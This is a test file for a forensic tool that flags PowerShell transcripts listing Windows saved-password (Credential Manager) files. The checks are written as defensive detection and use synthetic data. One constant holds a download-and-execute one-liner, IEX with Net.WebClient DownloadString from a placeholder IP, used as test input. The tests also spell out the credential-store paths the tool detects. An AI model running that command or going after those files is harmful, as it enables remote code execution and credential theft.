import { describe, it, expect } from "vitest";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { redactSecretText } from "../../src/analysis/anonSecrets.js";
import { COLLECTOR_RUN_NOTE } from "../../src/analysis/collectionTimeRows.js";
import { parsePsTranscript } from "../../src/analysis/psTranscriptImport.js";
import { applySeverityFloor } from "../../src/analysis/severityFloor.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";
import { applyToForensicEvent, runTagger } from "../../src/analysis/tagger.js";
import { compileText } from "../../src/analysis/taggerStore.js";
import { fakePemBase64 } from "../helpers/printedSecretSamples.js";

// #4185: a listing of the files Windows keeps saved passwords in is reported wherever it stands in a
// transcript's output, by one Medium event. Real importer and real rules, synthetic data only.

const RULES = compileText(
  readFileSync(fileURLToPath(new URL("../../data/tags.yaml", import.meta.url)), "utf8"),
);
const NAME = "PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt";
const SEP = "**********************";
const NOTE = "Saved-password files listed in this transcript have their own event";
const KEY_NOTE = "A Kubernetes client key printed in this transcript has its own event";
const HEAD = "PowerShell transcript lists saved-password files";
const file = (n = 1) => `${"0123456789ABCDEF".repeat(2).slice(0, 30)}${String(n).padStart(2, "0")}`;
const LOCAL = "C:\\Users\\alice\\AppData\\Local\\Microsoft\\Credentials";
const ROAMING = "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Credentials";
const MANY = Array.from({ length: 2500 }, (_, i) => `printed line ${i}`);
const DOWNLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')";

/** What Get-ChildItem prints for one folder. */
const table = (folder: string, ...names: string[]): string[] => [
  "",
  `    Directory: ${folder}`,
  "",
  "Mode                 LastWriteTime         Length Name",
  "----                 -------------         ------ ----",
  ...names.map((name) => `-a-hs-          1/2/2099   3:04 AM          11068 ${name}`),
];
const json = (...paths: string[]) => JSON.stringify(paths.map((FullName) => ({ Length: 11068, FullName })));

const session = (printed: string[], typed = ["Get-Thing"]): string[] => [
  SEP,
  "Windows PowerShell transcript start",
  "Start time: 20990102030405",
  "Username: EXAMPLE\\alice",
  "Machine: WS01 (Microsoft Windows NT 10.0.19045.0)",
  "Host Application: powershell.exe",
  "Process ID: 4242",
  SEP,
  ...typed.flatMap((command) => [SEP, "Command start time: 20990102031000", SEP, `PS>${command}`]),
  ...printed,
];
const parseFile = (lines: string[], opts = {}) => parsePsTranscript(lines.join("\r\n"), NAME, opts).events;
const row = (RawData: string, name = NAME) =>
  JSON.stringify({
    TimeGenerated: "2099-01-02T03:10:00Z",
    Computer: "ws01.example.test",
    FilePath: `C:\\Transcripts\\${name}`,
    RawData,
  });
const parseRows = (lines: string[]) =>
  parsePsTranscript(lines.map((l) => row(l)).join("\n"), "x.jsonl").events;

type Row = ReturnType<typeof parseFile>[number];
const isOutput = (e: Row) => e.description.startsWith("PowerShell transcript output");
const listings = (events: Row[]) => events.filter((e) => e.description.startsWith(HEAD));
/** The rows above Info once the tag rules ran, with the tags they got. */
const graded = (events: Row[]) =>
  events
    .map((e, i) => {
      const event = {
        ...e,
        id: `e${i}`,
        relatedFindingIds: [],
        sourceScreenshots: [],
      } as unknown as ForensicEvent;
      const tagged = runTagger([event], RULES).perEvent[0];
      return { event: tagged ? applyToForensicEvent(event, tagged) : event, tags: tagged?.tags ?? [] };
    })
    .filter((r) => r.event.severity !== "Info");

const expectOneListing = (events: Row[], folder = LOCAL, files = 1) => {
  const rows = graded(events);
  expect(rows.map((r) => [r.event.severity, r.event.mitreTechniques])).toEqual([["Medium", ["T1555.004"]]]);
  expect(rows[0].event.description).toBe(`${HEAD} [EXAMPLE\\alice]: ${folder}`);
  expect(rows[0].event.message).toContain(`${folder} (${files} file${files === 1 ? "" : "s"})`);
  expect(rows[0].tags).toEqual(expect.arrayContaining(["credential-store", "credential-access"]));
  expect(JSON.stringify(rows[0].event)).not.toContain(file());
};

describe("#4185 a listing of saved-password files in transcript output", () => {
  const SYSTEM = "C:\\Windows\\System32\\config\\systemprofile\\AppData\\Local\\Microsoft\\Credentials";
  const SHARE = "\\\\ws02.example.test\\c$\\Users\\Jane Doe\\AppData\\Local\\Microsoft\\Credentials";
  const shapes: Array<[string, string[], string]> = [
    ["a full path", [`${LOCAL}\\${file()}`], LOCAL],
    ["a full path in lower case", [`${LOCAL}\\${file()}`.toLowerCase()], LOCAL.toLowerCase()],
    ["the SYSTEM profile", [`${SYSTEM}\\${file()}`], SYSTEM],
    ["a path on another computer", [`${SHARE}\\${file()}`], SHARE],
    ["a table under its folder", table(LOCAL, file()), LOCAL],
    ["a table of a folder on another computer", table(SHARE, file()), SHARE],
    [
      "dir in cmd",
      [
        ` Directory of ${LOCAL}`,
        "",
        "01/02/2099  03:04 AM    <DIR>          .",
        `01/02/2099  03:04 AM            11,068 ${file()}`,
      ],
      LOCAL,
    ],
    ["a property list", [`FullName : ${LOCAL}\\${file()}`, "Length   : 11068"], LOCAL],
    ["JSON", [json(`${LOCAL}\\${file()}`)], LOCAL],
    ["JSON inside JSON", [JSON.stringify({ out: json(`${LOCAL}\\${file()}`) })], LOCAL],
    ["JSON of a path on another computer", [json(`${SHARE}\\${file()}`)], SHARE],
  ];
  it.each(shapes)("is one Medium event: %s", (_name, lines, folder) => {
    expectOneListing(parseFile(session(["first line", ...lines])), folder);
    expectOneListing(parseRows(session(["first line", ...lines])), folder);
  });

  it("is reported after the kept output lines, in both input forms", () => {
    for (const lines of [[`${LOCAL}\\${file()}`], table(LOCAL, file())])
      for (const events of [
        parseFile(session([...MANY, ...lines])),
        parseRows(session([...MANY, ...lines])),
      ]) {
        expect(events.some((e) => isOutput(e) && e.message?.includes(LOCAL))).toBe(false);
        expectOneListing(events);
      }
  });

  it("is reported at the end of a line that is too long to keep", () => {
    const others = Array.from({ length: 400 }, (_, i) => `C:\\Users\\alice\\Documents\\note-${i}.txt`);
    expectOneListing(parseFile(session([json(...others, `${LOCAL}\\${file()}`)])));
  });

  it("is reported when the folder ends one output row and its files start the next", () => {
    const [blank, folder, ...files] = table(LOCAL, file());
    const before = Array.from({ length: 119 }, (_, i) => `${"x".repeat(95)}${String(i).padStart(4, "0")}`);
    const events = parseFile(session([...before, blank, folder, ...files]));
    const rows = events.filter(isOutput);
    expect(rows.filter((e) => e.message?.includes(LOCAL) && e.message.includes(file()))).toEqual([]);
    expectOneListing(events);
  });

  it("is reported when the event limit leaves no room for output", () => {
    const events = parseFile(session([`${LOCAL}\\${file()}`]), { maxEvents: 2 });
    expect(events.filter(isOutput)).toEqual([]);
    expect(listings(events)).toHaveLength(1);
  });

  it("is reported when a minimum severity drops the output rows", () => {
    const kept = applySeverityFloor(parseFile(session([`${LOCAL}\\${file()}`], [DOWNLOAD])), "Medium");
    expect(kept.filter(isOutput)).toEqual([]);
    expect(listings(kept)).toHaveLength(1);
  });

  it("is one event for several folders, with the right count for each", () => {
    // Every folder is listed twice, so its heading is a repeated line the second time.
    const both = [...table(LOCAL, file(1), file(2)), ...table(ROAMING, file(3))];
    const again = [...table(LOCAL, file(1), file(4)), ...table(ROAMING, file(3))];
    const [event, ...more] = listings(parseFile(session([...both, ...again])));
    expect(more).toEqual([]);
    expect(event.description).toBe(`${HEAD} [EXAMPLE\\alice]: ${LOCAL} (+1 more folder)`);
    expect(event.message).toContain(`${LOCAL} (3 files)`);
    expect(event.message).toContain(`${ROAMING} (1 file)`);
  });

  it("counts every file of a long listing, and one folder once however it is printed", () => {
    const names = Array.from({ length: 40 }, (_, i) => file(i));
    const lines = [...table(LOCAL, ...names), json(`${LOCAL}\\${file(1)}`), `${LOCAL}\\${file(2)}`];
    expectOneListing(parseFile(session(lines)), LOCAL, 40);
  });

  it("names the first 20 folders and counts the rest", () => {
    const paths = Array.from({ length: 23 }, (_, i) => `${LOCAL.replace("alice", `user${i}`)}\\${file()}`);
    const [event] = listings(parseFile(session(paths)));
    expect(event.description).toMatch(/\(\+22 more folders\)$/);
    expect(event.message?.match(/\(1 file\)/g)).toHaveLength(20);
    expect(event.message).toContain("Further folders: 3");
  });

  it("takes the time of its own line, not of the first output", () => {
    const later = [SEP, "Command start time: 20990102050000", SEP, "PS>Get-Other", `${LOCAL}\\${file()}`];
    const [event] = listings(parseFile(session(["first line", ...later])));
    expect(event.timestamp).toBe("2099-01-02T05:00:00Z");
  });

  it("is one row with a count when two transcripts of an export show the same listing", () => {
    const lines = session(table(LOCAL, file()));
    const rows = [NAME, NAME.replace("AbCdEf12", "GhIjKl34")].flatMap((n) => lines.map((l) => row(l, n)));
    const found = listings(parsePsTranscript(rows.join("\n"), "x.jsonl").events);
    expect(found.map((e) => e.count)).toEqual([2]);
  });

  it("notes it only on the output rows that name the folder, and leaves their description alone", () => {
    const long = Array.from({ length: 300 }, (_, i) => `${"word ".repeat(12)}${i}`);
    const events = parseFile(session(["users:", json(`${LOCAL}\\${file()}`), ...long]));
    expectOneListing(events); // the rule sees the note, so it raises no second row
    const rows = events.filter(isOutput);
    expect(rows.length).toBeGreaterThan(1);
    expect(rows.map((e) => e.message?.includes(`\n${NOTE}\n`))).toEqual(rows.map((_, i) => i === 0));
    expect(rows[0].description).toMatch(
      /^PowerShell transcript output \[EXAMPLE\\alice\]: users: \(\+\d+ more/,
    );
    const without = parseFile(session([LOCAL, "nothing here"]));
    expect(without.some((e) => e.message?.includes(NOTE))).toBe(false);
  });

  it("carries both notes when one row also holds a Kubernetes client key", () => {
    const key = `client-key-data: ${fakePemBase64("EC PRIVATE KEY")}`;
    const events = parseFile(session([key, `${LOCAL}\\${file()}`]));
    expect(events.filter(isOutput)[0].message).toContain(`\n${KEY_NOTE}\n${NOTE}\n`);
    expect(
      graded(events)
        .map((r) => r.event.severity)
        .sort(),
    ).toEqual(["High", "Medium"]);
  });

  it("keeps the collection-tool note last", () => {
    const typed = ["Import-Module Microsoft-Extractor-Suite", "Get-UALAll"];
    const events = parseFile(session([`${LOCAL}\\${file()}`], typed));
    const [output] = events.filter(isOutput);
    expect(output.message).toContain(`\n${NOTE}\n`);
    for (const e of [output, listings(events)[0]])
      expect(e.message?.endsWith(`\n${COLLECTOR_RUN_NOTE}`)).toBe(true);
  });

  it("reaches the AI unchanged by the secret masking", () => {
    const events = parseFile(session([`${LOCAL}\\${file()}`]));
    const [event] = listings(events);
    for (const text of [event.description, event.message ?? "", `x\n${NOTE}\n`])
      expect(redactSecretText(text)).toBe(text);
  });

  const guid = "0a1b2c3d-0000-4000-8000-0a1b2c3d4e5f";
  it.each([
    ["the folder alone", [LOCAL]],
    ["the folder in a sentence", [`Cannot open ${LOCAL} now`, `id ${file()}`]],
    ["the parent folder", table(LOCAL.replace("\\Credentials", ""), file())],
    [
      "a machine key file",
      [`C:\\ProgramData\\Microsoft\\Crypto\\RSA\\MachineKeys\\${file().toLowerCase()}_${guid}`],
    ],
    [
      "the certificate cache",
      table("C:\\Users\\alice\\AppData\\LocalLow\\Microsoft\\CryptnetUrlCache", file()),
    ],
    ["an empty folder, then another one", [...table(LOCAL), ...table("C:\\Data\\cache", file())]],
    ["an empty folder, then a share", [...table(LOCAL), ...table("\\\\fs01\\data\\cache", file())]],
    ["a file name far below the folder", [LOCAL, ...MANY.slice(0, 150), file()]],
  ])("gives no event of its own: %s", (_name, lines) => {
    expect(listings(parseFile(session(lines)))).toEqual([]);
  });

  it("reads a long run of near misses quickly", () => {
    const near = [`${LOCAL}\\`.repeat(6000), "\\Microsoft".repeat(20_000), "\\".repeat(100_000)];
    const start = Date.now();
    expect(listings(parseFile(session(near)))).toEqual([]);
    expect(Date.now() - start).toBeLessThan(5000);
  });
});
